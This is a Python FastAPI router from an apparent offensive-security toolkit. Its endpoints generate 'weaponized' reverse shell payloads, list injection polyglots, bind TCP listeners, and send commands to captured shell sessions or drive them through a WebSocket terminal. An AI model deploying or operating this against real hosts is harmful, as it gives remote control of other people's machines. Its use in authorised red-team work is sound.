"""
NetSpecter Dashboard REST & WebSocket API: Weaponized Payloads & Reverse Shells.
Provides payload generation, polyglots catalog, background TCP listener controls,
and live interactive terminal session management.
"""

from __future__ import annotations

import asyncio
from typing import Any

from fastapi import APIRouter, HTTPException, WebSocket, WebSocketDisconnect
from pydantic import BaseModel, Field

from netspecter.exploit.payloads.generator import ReverseShellGenerator
from netspecter.exploit.payloads.listener import ShellListenerManager
from netspecter.exploit.payloads.models import (
    EncodingType,
    GeneratedPayload,
    PayloadRequest,
    ShellLanguage,
    ShellPlatform,
    ShellSession,
    ShellSessionStatus,
    ShellType,
)
from netspecter.exploit.payloads.polyglots import BUILTIN_POLYGLOTS

payload_router = APIRouter(prefix="/api/payloads", tags=["Payloads & Reverse Shells"])


class StartListenerRequest(BaseModel):
    """Payload to start a TCP reverse shell listener."""

    port: int = Field(default=4444, ge=1, le=65535)
    host: str = "0.0.0.0"


class StopListenerRequest(BaseModel):
    """Payload to stop a TCP reverse shell listener."""

    port: int = Field(default=4444, ge=1, le=65535)


class CommandDispatchPayload(BaseModel):
    """Payload to send shell command to an active session."""

    command: str
    timeout: float = 2.0


@payload_router.get("/templates")
async def get_payload_templates() -> dict[str, Any]:
    """Returns all available shell languages, platforms, encodings, and types."""
    return {
        "languages": [
            {
                "id": lang.value,
                "name": lang.name.capitalize(),
                "default_binary": "powershell.exe"
                if lang == ShellLanguage.POWERSHELL
                else "/bin/bash",
                "supports_tls": lang
                in (ShellLanguage.PYTHON, ShellLanguage.POWERSHELL, ShellLanguage.SOCAT),
            }
            for lang in ShellLanguage
        ],
        "platforms": [p.value for p in ShellPlatform],
        "shell_types": [st.value for st in ShellType],
        "encodings": [
            {"id": enc.value, "label": enc.name.replace("_", " ").title()} for enc in EncodingType
        ],
    }


@payload_router.get("/polyglots")
async def get_polyglots_catalog() -> dict[str, Any]:
    """Retrieves all embedded universal injection polyglots."""
    return {"polyglots": [p.model_dump() for p in BUILTIN_POLYGLOTS]}


@payload_router.post("/generate", response_model=GeneratedPayload)
async def generate_payload_endpoint(req: PayloadRequest) -> GeneratedPayload:
    """Generates tailored weaponized reverse shell payload."""
    try:
        return ReverseShellGenerator.generate(req)
    except Exception as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@payload_router.get("/listeners")
async def list_listeners_endpoint() -> dict[str, Any]:
    """Lists all active TCP listeners and active connections."""
    manager = ShellListenerManager.get_instance()
    return {"listeners": manager.list_listeners()}


@payload_router.post("/listeners/start")
async def start_listener_endpoint(req: StartListenerRequest) -> dict[str, Any]:
    """Binds an asynchronous TCP reverse shell listener."""
    manager = ShellListenerManager.get_instance()
    res = await manager.start_listener(port=req.port, host=req.host)
    if not res.get("success"):
        raise HTTPException(status_code=400, detail=res.get("error", "Failed to start listener"))
    return res


@payload_router.post("/listeners/stop")
async def stop_listener_endpoint(req: StopListenerRequest) -> dict[str, Any]:
    """Terminates an active TCP reverse shell listener."""
    manager = ShellListenerManager.get_instance()
    stopped = await manager.stop_listener(port=req.port)
    return {"success": stopped, "port": req.port}


@payload_router.get("/sessions")
async def list_sessions_endpoint() -> dict[str, Any]:
    """Lists all active and historical shell sessions."""
    manager = ShellListenerManager.get_instance()
    sessions = manager.list_sessions()
    return {"sessions": [s.model_dump() for s in sessions]}


@payload_router.get("/sessions/{session_id}", response_model=ShellSession)
async def get_session_endpoint(session_id: str) -> ShellSession:
    """Fetches details for a single shell session."""
    manager = ShellListenerManager.get_instance()
    session = manager.get_session(session_id)
    if not session:
        raise HTTPException(status_code=404, detail=f"Session {session_id} not found")
    return session


@payload_router.post("/sessions/{session_id}/command")
async def send_command_endpoint(session_id: str, payload: CommandDispatchPayload) -> dict[str, Any]:
    """Dispatches command to an active shell session and collects output."""
    manager = ShellListenerManager.get_instance()
    output = await manager.send_command(session_id, payload.command, timeout=payload.timeout)
    return {
        "session_id": session_id,
        "command": payload.command,
        "output": output,
    }


@payload_router.delete("/sessions/{session_id}")
async def close_session_endpoint(session_id: str) -> dict[str, Any]:
    """Disconnects and removes an active shell session."""
    manager = ShellListenerManager.get_instance()
    closed = await manager.close_session(session_id)
    return {"success": closed, "session_id": session_id}


@payload_router.websocket("/ws/{session_id}")
async def shell_terminal_websocket(websocket: WebSocket, session_id: str) -> None:
    """Interactive bidirectional terminal WebSocket for Web SOC shell console."""
    await websocket.accept()
    manager = ShellListenerManager.get_instance()
    conn = manager.active_connections.get(session_id)

    if not conn or conn.session.status != ShellSessionStatus.CONNECTED:
        await websocket.send_text("[Connection terminated or session not found]\r\n")
        await websocket.close()
        return

    # Subscribe to raw output stream
    loop = asyncio.get_event_loop()

    def _on_output(text: str) -> None:
        asyncio.run_coroutine_threadsafe(websocket.send_text(text), loop)

    conn.subscribers.append(_on_output)

    try:
        while conn.session.status == ShellSessionStatus.CONNECTED:
            data = await websocket.receive_text()
            if data:
                # Forward keystroke or command to shell stream
                conn.writer.write(data.encode("utf-8"))
                await conn.writer.drain()
    except WebSocketDisconnect:
        pass
    except Exception:
        pass
    finally:
        if _on_output in conn.subscribers:
            conn.subscribers.remove(_on_output)
